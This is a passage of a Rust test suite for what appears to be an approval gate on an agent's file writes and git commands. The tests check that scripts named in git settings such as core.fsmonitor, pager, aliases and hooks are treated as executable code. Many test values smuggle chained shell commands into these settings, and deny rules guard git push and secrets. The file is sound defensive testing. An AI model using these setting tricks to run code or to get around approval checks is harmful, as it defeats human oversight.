                    "{config} {action} {v:?}"
                );
            }
            for action in opens_pager {
                let v = evaluate_on_disk(rules(), &ws, &[&lock, &mine], action, ".");
                assert_eq!(v.decision, Decision::RequireApproval, "{config} {action}");
            }
        }
        let (_dir, ws, _root) = repo("[core]\n\tpager = ./tools/pager.sh\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/pager.sh").decision,
            Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_a_quoted_file_name_with_spaces_is_still_a_place_in_every_mode() {
        for (config, place) in [
            ("[core]\n\tfsmonitor = sh \\\"my fsm.sh\\\"\n", "my fsm.sh"),
            ("[core]\n\tfsmonitor = sh 'tools/my fsm'\n", "tools/my fsm"),
            ("[core]\n\tfsmonitor = sh -c ./fsm.sh\n", "fsm.sh"),
            (
                "[core]\n\tfsmonitor = \\\"./my tools/fsm\\\"\n",
                "my tools/fsm",
            ),
        ] {
            let (_dir, ws, _root) = repo(config);
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[], "write_file", place).decision,
                Decision::RequireApproval,
                "{config}"
            );
            assert!(
                evaluate_on_disk(rules(), &ws, &[], "write_file", "src/a.rs").decision
                    < Decision::RequireApproval,
                "{config}"
            );
        }
    }

    #[test]
    fn agp_13_continued_lines_are_read_and_outside_includes_do_not_fill_the_cap() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let (_dir, ws, _root) = repo("[core]\n\tpager = less \\\n -R\n[user]\n\tname = x\n");
        assert!(
            evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision
                < Decision::RequireApproval
        );
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = sh \\\n tools/f.sh\n");
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/f.sh").decision,
            Decision::RequireApproval
        );
        for broken in [
            "[core]\n\tpager = less \\",
            "[core] \\\n\tpager = less\n",
            "[core]\n\tpager = less \\ \n",
        ] {
            let (_dir, ws, _root) = repo(broken);
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
                Decision::RequireApproval,
                "{broken:?}"
            );
        }
        let (dir, _ws, root) = repo("[core]\n\tbare = false\n");
        let global = dir.path().join("global.gitconfig");
        let mut text = String::new();
        for i in 0..40 {
            let name = format!("i{i}.gitconfig");
            std::fs::write(dir.path().join(&name), "[user]\n\tname = x\n").unwrap();
            text.push_str(&format!("[includeIf \"gitdir:x{i}/\"]\n\tpath = {name}\n"));
        }
        std::fs::write(&global, &text).unwrap();
        let code = git_code_with(&root, std::slice::from_ref(&global));
        assert!(
            code.places
                .iter()
                .all(|(p, _)| path_key(p) != path_key(&root)),
            "{:?}",
            code.places
        );
        let mut inside = String::from("[core]\n\tbare = false\n");
        for i in 0..20 {
            inside.push_str(&format!("[include]\n\tpath = j{i}.cfg\n"));
        }
        let (_dir2, _ws2, root2) = repo(&inside);
        let code = git_code_with(&root2, std::slice::from_ref(&global));
        assert!(
            code.places
                .iter()
                .any(|(p, _)| path_key(p) == path_key(&root2))
        );
    }

    #[test]
    fn agp_13_an_index_hook_ending_in_exe_makes_diff_and_describe_ask() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let (_dir, ws, root) = repo("[core]\n\tbare = false\n");
        let hooks = root.join(".git").join("hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("post-index-change.sample"), "x").unwrap();
        std::fs::write(hooks.join("pre-commit"), "x").unwrap();
        let disk = |command: &str| evaluate_on_disk(rules(), &ws, &[&lock], command, ".").decision;
        assert!(disk("git diff") < Decision::RequireApproval);
        std::fs::write(hooks.join("post-index-change.EXE"), "MZ").unwrap();
        assert_eq!(disk("git diff"), Decision::RequireApproval);
        assert_eq!(disk("git describe --dirty"), Decision::RequireApproval);
        assert!(disk("git log") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_git_config_global_replaces_the_global_files_and_xdg_comes_first() {
        fn env(
            pairs: &'static [(&'static str, &'static str)],
        ) -> impl Fn(&str) -> Option<std::ffi::OsString> {
            move |name| {
                pairs
                    .iter()
                    .find(|(k, _)| *k == name)
                    .map(|(_, v)| std::ffi::OsString::from(v))
            }
        }
        let keys = |files: Vec<PathBuf>| files.iter().map(|f| path_key(f)).collect::<Vec<_>>();
        let plain = keys(outside_setting_files_from(env(&[
            ("ProgramFiles", "C:/PF"),
            ("USERPROFILE", "C:/Users/dev"),
        ])));
        assert_eq!(
            plain,
            [
                "c:/pf/git/etc/gitconfig",
                "c:/users/dev/.config/git/config",
                "c:/users/dev/.gitconfig"
            ]
        );
        let xdg = keys(outside_setting_files_from(env(&[
            ("USERPROFILE", "C:/Users/dev"),
            ("XDG_CONFIG_HOME", "D:/xdg"),
        ])));
        assert_eq!(xdg, ["d:/xdg/git/config", "c:/users/dev/.gitconfig"]);
        let global = keys(outside_setting_files_from(env(&[
            ("ProgramFiles", "C:/PF"),
            ("USERPROFILE", "C:/Users/dev"),
            ("XDG_CONFIG_HOME", "D:/xdg"),
            ("GIT_CONFIG_GLOBAL", "E:/team/git.cfg"),
            ("GIT_CONFIG_SYSTEM", "E:/sys.cfg"),
        ])));
        assert_eq!(
            global,
            ["c:/pf/git/etc/gitconfig", "e:/sys.cfg", "e:/team/git.cfg"]
        );
        let empty = keys(outside_setting_files_from(env(&[
            ("USERPROFILE", "C:/Users/dev"),
            ("GIT_CONFIG_GLOBAL", ""),
        ])));
        assert_eq!(
            empty,
            ["c:/users/dev/.config/git/config", "c:/users/dev/.gitconfig"]
        );
    }

    fn in_git_config(value: &str) -> String {
        format!(
            "[core]\n\tfsmonitor = \"{}\"\n",
            value.replace('\\', "\\\\").replace('"', "\\\"")
        )
    }

    fn read_setting_value(value: &str, command: bool) -> GitCode {
        let mut code = GitCode::default();
        let setting = SettingValue {
            name: "core.fsmonitor".to_owned(),
            value,
            no_shell: false,
            command,
            used: SettingUse::Always,
            depth: 0,
        };
        code.read_value(&setting, Path::new("C:\\w"), "c:\\w", &[]);
        code
    }

    fn read_fsmonitor(value: &str) -> GitCode {
        read_setting_value(value, true)
    }

    #[test]
    fn agp_13_empty_quoted_words_are_kept_and_an_option_value_of_dash_c_is_read_both_ways() {
        let word = |w: &str| (w.to_owned(), false);
        for sh in [false, true] {
            assert_eq!(
                value_tokens("git -C '' -c x", sh),
                vec![word("git"), word("-C"), word(""), word("-c"), word("x")]
            );
            assert_eq!(value_tokens("a \"\"", sh), vec![word("a"), word("")]);
            assert_eq!(value_tokens("'a'  b  ", sh), vec![word("a"), word("b")]);
            assert_eq!(value_tokens("a  b", sh), vec![word("a"), word("b")]);
        }
        let tool = Path::new("C:\\w").join("tools/t.sh");
        for value in [
            "git -C '' -c alias.x=!tools/t\\\\.sh x",
            "git -C \"\" -c alias.x=!tools/t\\\\.sh x",
            "git --namespace '' -c alias.x=!tools/t\\\\.sh x",
            "git --attr-source '' -c alias.x=!tools/t\\\\.sh x",
            "git --work-tree '' -C '' -c alias.x=!tools/t\\\\.sh x",
            "git -C -c alias.x=!tools/t\\\\.sh x",
            "git -C -calias.x=!tools/t\\\\.sh x",
        ] {
            let code = read_fsmonitor(value);
            assert!(
                code.places.iter().any(|(p, _)| *p == tool),
                "{value} {:?}",
                code.places
            );
        }
        for value in [
            "git -C . status -c alias.x=!tools/t\\\\.sh",
            "git -C -c status -c alias.x=!tools/t\\\\.sh",
        ] {
            let code = read_fsmonitor(value);
            assert!(
                code.places.iter().any(|(p, _)| *p == tool),
                "{value} {:?}",
                code.places
            );
            assert!(code.unsure.is_some(), "{value}");
        }
        for value in [
            "git -C --config-env alias.x=V x",
            "git --config-env=alias.x=V x",
        ] {
            let code = read_setting_value(value, false);
            assert!(
                code.unsure
                    .as_deref()
                    .is_some_and(|w| w.contains("environment variable")),
                "{value} {:?}",
                code.unsure
            );
        }
        assert!(
            read_setting_value("git -C . x", false)
                .unsure
                .is_none_or(|w| !w.contains("environment variable"))
        );
        for value in [
            "git -C '' -c alias.x=!tools/t.sh x",
            "git -C \"\" -c alias.x=!tools/t.sh x",
        ] {
            let (_dir, ws, _root) = repo(&in_git_config(value));
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/t.sh").decision,
                Decision::RequireApproval,
                "{value}"
            );
            assert!(
                evaluate_on_disk(rules(), &ws, &[], "write_file", "src/a.rs").decision
                    < Decision::RequireApproval,
                "{value}"
            );
        }
    }

    #[test]
    fn agp_13_env_reads_combined_short_options_and_its_split_string_without_calling_itself() {
        let tokens = |value: &str| value_tokens(value, true);
        let program = |value: &str| {
            env_command(&tokens(value))
                .0
                .map(|words| words.into_iter().map(|(w, _)| w).collect::<Vec<_>>())
        };
        let git = Some(vec!["git".to_owned(), "x".to_owned()]);
        for value in [
            "env -vu A git x",
            "env -iC dir git x",
            "env -uA git x",
            "env -ivu A git x",
            "env -0 -u A git x",
            "env --unset=A git x",
            "env --un A git x",
            "env --chdir . git x",
            "env -i -- env -u A git x",
            "env env env git x",
            "env A=1 B=2 git x",
            "/usr/bin/env git x",
            "env.exe git x",
            "env -S 'git x'",
            "env -S\"git x\"",
            "env --split-string='git x'",
            "env -S 'env -u A' git x",
        ] {
            assert_eq!(program(value), git, "{value}");
        }
        assert!(env_command(&tokens("env -S 'git x'")).1);
        assert!(!env_command(&tokens("env -u A git x")).1);
        for value in [
            "env -u git x",
            "env -vu git x",
            "env -iC git x",
            "env -S x git x",
        ] {
            assert_ne!(program(value), git, "{value}");
        }
        assert_eq!(program("env -u"), None);
        assert_eq!(program("env"), None);
        assert_eq!(program("git x"), None);
        let tool = Path::new("C:\\w").join("tools/t.sh");
        let code = read_fsmonitor("env -S 'git -c alias.x=!tools/t\\\\.sh x'");
        assert!(code.places.iter().any(|(p, _)| *p == tool));
        assert!(code.unsure.is_some());
        assert!(
            read_setting_value("env -S git", false)
                .unsure
                .is_some_and(|w| w.contains("split by env itself"))
        );
        assert!(read_setting_value("env -u A git", false).unsure.is_none());
        let deep = format!("{}git -c alias.x=!tools/t\\\\.sh x", "env -u A ".repeat(60));
        assert!(read_fsmonitor(&deep).places.iter().any(|(p, _)| *p == tool));
        let (_dir, ws, _root) = repo(&in_git_config("env -vu A git -c alias.x=!tools/t.sh x"));
        assert_eq!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/t.sh").decision,
            Decision::RequireApproval
        );
        assert!(
            evaluate_on_disk(rules(), &ws, &[], "write_file", "src/a.rs").decision
                < Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_a_setting_too_long_to_read_word_by_word_is_unsure_and_keeps_every_path() {
        let tool = Path::new("C:\\w").join("tools/t.sh");
        let top = Path::new("C:\\w");
        let many = format!(
            "{}git -c alias.x=!tools/t.sh x",
            "env ".repeat(MAX_SETTING_WORDS)
        );
        let long = format!("sh tools/t.sh {}", "x".repeat(MAX_SETTING_BYTES));
        for value in [many.as_str(), long.as_str()] {
            let code = read_fsmonitor(value);
            assert!(
                code.unsure
                    .as_deref()
                    .is_some_and(|w| w.contains("too long")),
                "{:?}",
                code.unsure
            );
            assert!(code.places.iter().any(|(p, _)| *p == tool));
        }
        let short = format!(
            "{}git -c alias.x=!tools/t.sh x",
            "env ".repeat(MAX_SETTING_WORDS / 2)
        );
        let code = read_fsmonitor(&short);
        assert!(code.places.iter().any(|(p, _)| *p == tool));
        assert!(
            code.unsure
                .as_deref()
                .is_none_or(|w| !w.contains("too long"))
        );
        let names = (0..MAX_SETTING_PLACES + 10)
            .map(|i| format!("d/f{i}"))
            .collect::<Vec<_>>()
            .join(" ");
        let mut code = GitCode::default();
        code.read_every_word(top, "w", &names, false);
        assert!(code.too_many.is_some());
        assert!(code.places.len() <= MAX_SETTING_PLACES);
        let mut code = GitCode::default();
        code.read_every_word(top, "w", "sh . ./ tools/t.sh", false);
        assert!(code.places.iter().any(|(p, _)| *p == tool));
        assert!(
            code.places
                .iter()
                .all(|(p, _)| *p != top && *p != top.join("."))
        );
        assert!(code.too_many.is_none());
    }

    #[test]
    fn agp_13_long_and_deeply_nested_settings_finish_quickly_on_a_small_stack() {
        let nested = |levels: usize, copies: usize| {
            let mut deep = "!tools/t.sh".to_owned();
            for _ in 0..levels {
                let inner = deep.replace('\\', "\\\\").replace(' ', "\\ ");
                let sets = vec![format!("-c alias.x={inner}"); copies].join(" ");
                deep = format!("!git {sets} x");
            }
            deep
        };
        let values = [
            format!("{}git status", "env ".repeat(2000)),
            format!("{}git -c alias.x=!tools/t.sh x", "env ".repeat(2000)),
            format!("{}git -c alias.x=!tools/t.sh x", "env -u A ".repeat(1000)),
            format!("sh tools/t.sh;{}", "a;".repeat(100_000)),
            format!("sh tools/t.sh {}", "a ".repeat(100_000)),
            nested(MAX_NESTED_SETTINGS + 4, 1),
            nested(6, 2),
        ];
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for value in values {
            let config = in_git_config(&value);
            let (_dir, ws, _root) = repo(&config);
            let names_tool = value.contains("tools/t.sh");
            let too_long = value.len() > MAX_SETTING_BYTES && value.contains(';');
            let lock = lock.clone();
            let started = std::time::Instant::now();
            let judged = std::thread::Builder::new()
                .stack_size(1 << 20)
                .spawn(move || {
                    let tool =
                        evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/t.sh").decision;
                    let other =
                        evaluate_on_disk(rules(), &ws, &[], "write_file", "src/a.rs").decision;
                    let git = evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision;
                    (tool, other, git)
                })
                .unwrap()
                .join();
            let took = started.elapsed();
            let shown: String = value.chars().take(40).collect();
            let (tool, other, git) = judged.unwrap_or_else(|_| panic!("{shown}"));
            assert!(took < std::time::Duration::from_secs(2), "{shown} {took:?}");
            if names_tool {
                assert_eq!(tool, Decision::RequireApproval, "{shown}");
            }
            if too_long {
                assert_eq!(other, Decision::RequireApproval, "{shown}");
            } else {
                assert!(other < Decision::RequireApproval, "{shown}");
            }
            assert_eq!(git, Decision::RequireApproval, "{shown}");
        }
        let dir = tempfile::tempdir().unwrap();
        let top = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        let deep = top.join(format!("{}\\", "a".repeat(200)).repeat(2_000));
        let back = deep.join("..").join("b");
        let started = std::time::Instant::now();
        let mut disk = DiskLookups::default();
        assert_eq!(path_key(&disk.real_path(&deep)), path_key(&deep));
        assert_eq!(disk.real_path(&back), back);
        std::fs::write(top.join("y"), "y").unwrap();
        assert_eq!(
            path_key(&disk.real_path(&top.join("x").join("..").join("y"))),
            path_key(&top.join("y"))
        );
        assert!(started.elapsed() < std::time::Duration::from_secs(2));
    }

    #[test]
    fn agp_13_a_setting_file_that_cannot_be_read_makes_the_whole_workspace_a_place() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for config in [
            "[core]\n\tfsmonitor = sh tools/t.sh\n[x]\n\ty = a\rb\n",
            "[x]\n\ty = a\u{1}b\n[core]\n\tfsmonitor = \"x;sh 'tools/t.sh' . ./\"\n",
            "[x]\n\ty = a\rb\n",
            "[core]\n\tfsmonitor = \"cmd /c \\\"cd\u{b}sub & t.bat\\\"\"\n",
        ] {
            let (_dir, ws, _root) = repo(config);
            let write =
                |path: &str| evaluate_on_disk(rules(), &ws, &[], "write_file", path).decision;
            for path in ["tools/t.sh", "src/a.rs", "sub/t.bat"] {
                assert_eq!(write(path), Decision::RequireApproval, "{config:?} {path}");
            }
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
                Decision::RequireApproval,
                "{config:?}"
            );
        }
        let (_dir, ws, _root) = repo("[core]\n\tfsmonitor = sh tools/t.sh\n[x]\n\ty = a b\n");
        let write = |path: &str| evaluate_on_disk(rules(), &ws, &[], "write_file", path).decision;
        assert_eq!(write("tools/t.sh"), Decision::RequireApproval);
        assert!(write("src/a.rs") < Decision::RequireApproval);
    }

    #[test]
    fn agp_13_paths_inside_quotes_and_after_the_working_folder_are_places() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        for value in [
            "sh -c 'tools/t.sh;true'",
            "sh -c \"true; sh tools/t.sh\"",
            "x;sh \"$PWD/tools/t.sh\"",
            "sh ${PWD}/tools/t.sh",
            "sh \"${PWD}\"/tools/t.sh",
            "x;\"tools/t.sh\"",
            "x;'tools/t.sh'",
            "true&&sh tools/t.sh",
            "(tools/t.sh)",
            "{ tools/t.sh; }",
        ] {
            let (_dir, ws, _root) = repo(&in_git_config(value));
            let write =
                |path: &str| evaluate_on_disk(rules(), &ws, &[], "write_file", path).decision;
            assert_eq!(write("tools/t.sh"), Decision::RequireApproval, "{value}");
            assert!(write("src/a.rs") < Decision::RequireApproval, "{value}");
            assert!(
                write("tools/other.sh") < Decision::RequireApproval,
                "{value}"
            );
        }
        for (value, asks) in [
            ("sh $HOME/tools/t.sh", false),
            ("sh tools/*.sh", true),
            ("sh tool[s]/t.sh", true),
            ("sh tools/t.{sh,x}", true),
        ] {
            let (_dir, ws, _root) = repo(&in_git_config(value));
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[], "write_file", "tools/t.sh").decision
                    == Decision::RequireApproval,
                asks,
                "{value}"
            );
            assert_eq!(
                evaluate_on_disk(rules(), &ws, &[&lock], "git status", ".").decision,
                Decision::RequireApproval,
                "{value}"
            );
        }
        assert_eq!(
            without_working_folder("a $PWD/b ${PWD}\\c \"$PWD\"/d $PWDX/e $PWD"),
            "a b c d $PWDX/e $PWD"
        );
    }

    fn judged_in(config: &str, layers: &[&UserRules], action: &str, target: &str) -> Decision {
        let (_dir, ws, _root) = repo(config);
        evaluate_on_disk(rules(), &ws, layers, action, target).decision
    }

    #[test]
    fn agp_13_quotes_and_shells_nested_inside_a_value_still_keep_its_files() {
        let pad = "a ".repeat(MAX_SETTING_WORDS + 10);
        for value in [
            format!("sh too''ls/t.sh {pad}"),
            format!("sh too\\ls/t.sh {pad}"),
            format!("sh -c 'sh too'\\'''\\''ls/t.sh' {pad}"),
            format!("git -c alias.x='!sh too''ls/t.sh' x {pad}"),
            "sh -c 'sh too'\\'''\\''ls/t.sh'".to_owned(),
            "sh -c \"sh -c 'sh -c too\\\"\\\"ls/t.sh'\"".to_owned(),
            "sh -c 'sh too\\ls/t.sh'".to_owned(),
        ] {
            let config = in_git_config(&value);
            let shown: String = value.chars().take(50).collect();
            assert_eq!(
                judged_in(&config, &[], "write_file", "tools/t.sh"),
                Decision::RequireApproval,
                "{shown}"
            );
            assert!(
                judged_in(&config, &[], "write_file", "src/a.rs") < Decision::RequireApproval,
                "{shown}"
            );
            assert!(
                judged_in(&config, &[], "write_file", "tools/other.sh") < Decision::RequireApproval,
                "{shown}"
            );
        }
        let mut deep = "tools/t.sh z".to_owned();
        for _ in 0..MAX_NESTED_SETTINGS + 4 {
            deep = format!("\"{}\" z", deep.replace('\\', "\\\\").replace('"', "\\\""));
        }
        let mut code = GitCode::default();
        code.read_every_word(Path::new("C:\\w"), "w", &deep, false);
        assert!(
            code.too_many
                .as_deref()
                .is_some_and(|w| w.contains("nests quotes too deeply"))
        );
        let deep = format!("sh -c {deep}");
        assert_eq!(
            judged_in(&in_git_config(&deep), &[], "write_file", "src/a.rs"),
            Decision::RequireApproval
        );
        let mut code = GitCode::default();
        code.read_every_word(
            Path::new("C:\\w"),
            "w",
            "\"\\\"tools/t.sh z\\\" z\" z",
            false,
        );
        assert!(code.too_many.is_none());
        assert!(
            code.places
                .iter()
                .any(|(p, _)| *p == Path::new("C:\\w").join("tools/t.sh"))
        );
    }

    #[test]
    fn agp_13_a_setting_file_over_the_size_cap_is_not_read_and_the_whole_workspace_asks() {
        let lock = parse("DENY cmd:git push*", RuleSource::Locked, true).unwrap();
        let cap = usize::try_from(MAX_CONFIG_BYTES).unwrap();
        let mut config = "[core]\n\tbare = false\n".to_owned();
        while config.len() < cap {
            config.push_str("# padding\n");
        }
        config.truncate(cap);
        assert_eq!(config.len(), cap);
        assert!(judged_in(&config, &[], "write_file", "src/a.rs") < Decision::RequireApproval);
        assert!(judged_in(&config, &[&lock], "git status", ".") < Decision::RequireApproval);
        config.push('\n');
        assert_eq!(
            judged_in(&config, &[], "write_file", "src/a.rs"),
            Decision::RequireApproval
        );
        assert_eq!(
            judged_in(&config, &[&lock], "git status", "."),
            Decision::RequireApproval
        );
        let dir = tempfile::tempdir().unwrap();
        let file = dir.path().join("c");
        std::fs::write(&file, "abc").unwrap();
        assert_eq!(read_at_most(&file, 3).unwrap(), Some(b"abc".to_vec()));
        assert_eq!(read_at_most(&file, 2).unwrap(), None);
        assert!(read_at_most(&dir.path().join("none"), 2).is_err());
    }

    #[test]
    fn agp_13_disk_lookups_share_one_budget_and_past_it_the_whole_workspace_asks() {
        let dir = tempfile::tempdir().unwrap();
        let top = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        let mut disk = DiskLookups::default();
        let first = top.join("a").join("b").join("c");
        assert_eq!(disk.real_path(&first), first);
        let spent = MAX_DISK_LOOKUPS - disk.left;
        assert!(spent <= 4, "{spent}");
        let left = disk.left;
        assert_eq!(
            disk.real_path(&top.join("a").join("b").join("d")),
            top.join("a").join("b").join("d")
        );
        assert!(left - disk.left <= 1);
        let mut disk = DiskLookups {
            left: 1,
            ..DiskLookups::default()
        };
        let far = top.join("x").join("y");
        assert_eq!(disk.real_path(&far), far);
        assert!(disk.spent);
        assert_eq!(disk.real_path(&top.join("z")), top.join("z"));
        assert!(!disk.exists(&top, "nothing") || disk.spent);
        assert!(disk.exists(&top, "nothing"));
        std::fs::create_dir(top.join("real")).unwrap();
        assert_eq!(
            path_key(&disk.real_path_always(&top.join("REAL").join("n"))),
            path_key(&top.join("real").join("n"))
        );
        let settings = |count: usize| {
            let mut config = "[core]\n".to_owned();
            for setting in 0..count {
                let words: Vec<String> = (0..MAX_SETTING_WORDS - 2)
                    .map(|n| format!("w{setting}x{n}"))
                    .collect();
                config.push_str(&format!("\tfsmonitor = \"x {}\"\n", words.join(" ")));
            }
            config
        };
        let per = MAX_SETTING_WORDS - 2;
        assert!(judged_in(&settings(2), &[], "write_file", "src/a.rs") < Decision::RequireApproval);
        let over = settings(MAX_DISK_LOOKUPS / per + 2);
        assert_eq!(
            judged_in(&over, &[], "write_file", "src/a.rs"),
            Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_long_place_paths_spend_the_disk_budget_by_their_length() {
        let dir = tempfile::tempdir().unwrap();
        let top = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        let mut disk = DiskLookups {
            bytes_left: 8 * 1024,
            ..DiskLookups::default()
        };
        let short = top.join("a").join("b");
        assert_eq!(disk.real_path(&short), short);
        assert!(!disk.spent);
        let mut long = top.clone();
        for _ in 0..40 {
            long.push("p".repeat(100));
        }
        assert_eq!(disk.real_path(&long), long);
        assert!(disk.spent);
        assert!(disk.left > MAX_DISK_LOOKUPS - 40);
        assert_eq!(disk.real_path(&top.join("z")), top.join("z"));
        let deep = |parts: usize| in_git_config(&format!("sh {}t.sh", "a/".repeat(parts)));
        assert!(
            judged_in(&deep(2), &[], "write_file", "docs/notes.md") < Decision::RequireApproval
        );
        assert_eq!(
            judged_in(&deep(12_000), &[], "write_file", "docs/notes.md"),
            Decision::RequireApproval
        );
    }

    #[test]
    fn agp_13_a_top_folder_with_too_many_names_makes_the_whole_workspace_a_place() {
        let dir = tempfile::tempdir().unwrap();
        let top = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        std::fs::write(top.join("foo.txt"), "").unwrap();
        std::fs::write(top.join("bar"), "").unwrap();
        let mut code = GitCode::default();
        code.bare_word(&top, "foo", "w", true);
        assert!(
            code.bare_places
                .iter()
                .any(|(p, _)| *p == top.join("foo.txt"))
        );
        assert!(code.bare_overflow.is_empty());
        assert!(code.bare_too_many.is_none() && code.unsure.is_none());
        let mut code = GitCode::default();
        code.disk.names_limit = 1;
        let left = code.disk.left;
        for _ in 0..3 {
            code.bare_word(&top, "Foo.", "w", true);
            code.bare_word(&top, "qux", "w", false);
        }
        code.bare_word(&top, "a/b", "w", true);
        assert_eq!(code.disk.left, left);
        assert!(code.bare_places.is_empty());
        assert_eq!(code.bare_overflow.len(), 1);
        assert!(code.bare_overflow.contains_key(&top));
        assert!(
            code.bare_too_many
                .as_deref()
                .is_some_and(|why| why.contains("lists more than"))
        );
        assert!(code.unsure.is_some());
        let mut code = GitCode::default();
        code.disk.names_limit = 1;
        code.bare_word(&top, "", "w", true);
        code.bare_word(&top, "x:y", "w", true);
        assert!(code.bare_overflow.is_empty() && code.bare_too_many.is_none());
    }

    #[test]
    fn agp_13_past_the_top_listing_cap_a_bare_word_makes_every_write_ask_through_links_too() {
        let lock = parse("DENY secrets/**", RuleSource::Locked, true).unwrap();
        let (_dir, ws, root) = repo(&in_git_config("sh foo"));
        std::fs::create_dir_all(root.join("tools")).unwrap();
        std::fs::write(root.join("tools").join("t.sh"), "x").unwrap();
        junction(&root.join("foo.d"), &root.join("tools"));
        let issue = |layers: &[&UserRules], action: &str, target: &str, names_limit: usize| {
            let disk = DiskLookups {
                names_limit,
                ..DiskLookups::default()
            };
            git_code_issue_using(rules(), &ws, layers, (action, target), disk)
        };
        assert!(issue(&[&lock], "write_file", "tools/t.sh", MAX_TOP_NAMES).is_some());
        assert!(issue(&[&lock], "write_file", "docs/notes.md", MAX_TOP_NAMES).is_none());
        for target in [
            "tools/t.sh",
            "tools/new/y.sh",
            "docs/notes.md",
            "foo.d/t.sh",
        ] {
            assert!(
                issue(&[&lock], "write_file", target, 2).is_some(),
                "{target}"
            );
        }
        assert!(issue(&[&lock], "git status", ".", 2).is_some());
        assert!(issue(&[], "write_file", "docs/notes.md", 2).is_none());
        assert!(issue(&[], "write_file", "tools/t.sh", 2).is_none());
        std::fs::write(
            root.join(".git").join("config"),
            in_git_config("sh tools/t.sh"),
        )
        .unwrap();
        assert!(issue(&[&lock], "write_file", "tools/t.sh", 2).is_some());
        assert!(issue(&[&lock], "write_file", "docs/notes.md", 2).is_none());
    }

    #[test]
    fn agp_13_places_are_found_by_folder_in_one_pass() {
        let config = "[core]\n\tfsmonitor = \"sh tools/a/t.sh tools/b\"\n";
        let (_dir, ws, _root) = repo(config);
        let write =
            |target: &str| evaluate_on_disk(rules(), &ws, &[], "write_file", target).decision;
        for target in ["tools/a/t.sh", "tools/b", "tools/b/c/d.sh", "TOOLS/B/x"] {
            assert_eq!(write(target), Decision::RequireApproval, "{target}");
        }
        for target in [
            "tools/a",
            "tools/a/u.sh",
            "tools/bb/x",
            "tools",
            "docs/notes.md",
        ] {
            assert!(write(target) < Decision::RequireApproval, "{target}");
        }
    }

    #[test]
    fn agp_13_the_working_folder_with_extra_slashes_or_tilde_plus_is_the_top() {
        for value in [
            "sh $PWD//tools/t.sh",
            "sh \"$PWD\"//tools/t.sh",
            "sh $PWD\\/tools/t.sh",
            "sh ~+/tools/t.sh",
            "sh ~+//tools/t.sh",
            "x;sh ${PWD}///tools/t.sh",
        ] {
            let config = in_git_config(value);
            assert_eq!(
                judged_in(&config, &[], "write_file", "tools/t.sh"),
                Decision::RequireApproval,
                "{value}"
            );
            assert!(
                judged_in(&config, &[], "write_file", "tools/x.sh") < Decision::RequireApproval,
                "{value}"
            );
        }
        for value in [
            "sh a~+/tools/t.sh",
            "sh $HOME//tools/t.sh",
            "sh ~/tools/t.sh",
        ] {
            assert!(
                judged_in(&in_git_config(value), &[], "write_file", "tools/t.sh")
                    < Decision::RequireApproval,
                "{value}"
            );
        }
        assert_eq!(
            without_working_folder("~+/a b~+/c $PWD//d $PWD\\/e ~+"),
            "a b~+/c d e ~+"
        );
        assert!(value_pieces("sh ~+/t.sh").contains(&"~+/t.sh".to_owned()));
        assert!(value_pieces("sh ~+/t.sh").contains(&"t.sh".to_owned()));
    }

    #[test]
    fn agp_13_known_spellings_of_the_working_folder_are_the_top() {
        for value in [
            "sh ~+/tools/t.sh",
            "sh ~+//tools/t.sh",
            "sh \"~+\"/tools/t.sh",
            "sh $PWD''/tools/t.sh",
            "sh $PWD\"\"/tools/t.sh",
            "sh \"$PWD\"'/'tools/t.sh",
            "sh ${PWD%/}/tools/t.sh",
            "sh ${PWD%%/}/tools/t.sh",
            "sh $pwd/tools/t.sh",
            "sh ${pwd}/tools/t.sh",
            "sh $(pwd)/tools/t.sh",
            "sh $( pwd -P )/tools/t.sh",
            "sh `pwd`/tools/t.sh",
            "sh \"$(pwd)\"/tools/t.sh",
            "sh $(git rev-parse --show-toplevel)/tools/t.sh",
            "cd $(pwd)/tools && sh t.sh",
            "cd $(git rev-parse --show-toplevel)/tools && sh t.sh",
            "cd \"$(git rev-parse --show-toplevel)\" && sh tools/t.sh",
            "cmd /c \"%CD%\\tools\\t.sh\"",
            "cmd /c \"cd %cd%\\tools & t.sh\"",
            "pwsh -c 'Set-Location $(Get-Location)/tools; ./t.sh'",
            "pwsh -c 'Set-Location (Get-Location)/tools; ./t.sh'",
            "pwsh -c 'Set-Location (pwd)/tools; ./t.sh'",
        ] {
            let config = in_git_config(value);
            assert_eq!(
                judged_in(&config, &[], "write_file", "tools/t.sh"),
                Decision::RequireApproval,
                "{value}"
            );
            assert!(
                judged_in(&config, &[], "write_file", "docs/notes.md") < Decision::RequireApproval,
                "{value}"
            );
        }
        for value in [
            "sh ${PWD:-.}/tools/t.sh",
            "sh ${PWD#x}/tools/t.sh",
            "sh ${PWD:+tools}/t.sh",
            "sh ${PWD/#*/tools}/t.sh",
            "sh ${PWD##*/}/t.sh",
            "sh $(pwdx)/tools/t.sh",
            "sh $(ls)/tools/t.sh",
            "sh `git status`/tools/t.sh",
            "sh $(pwd -W)/tools/t.sh",
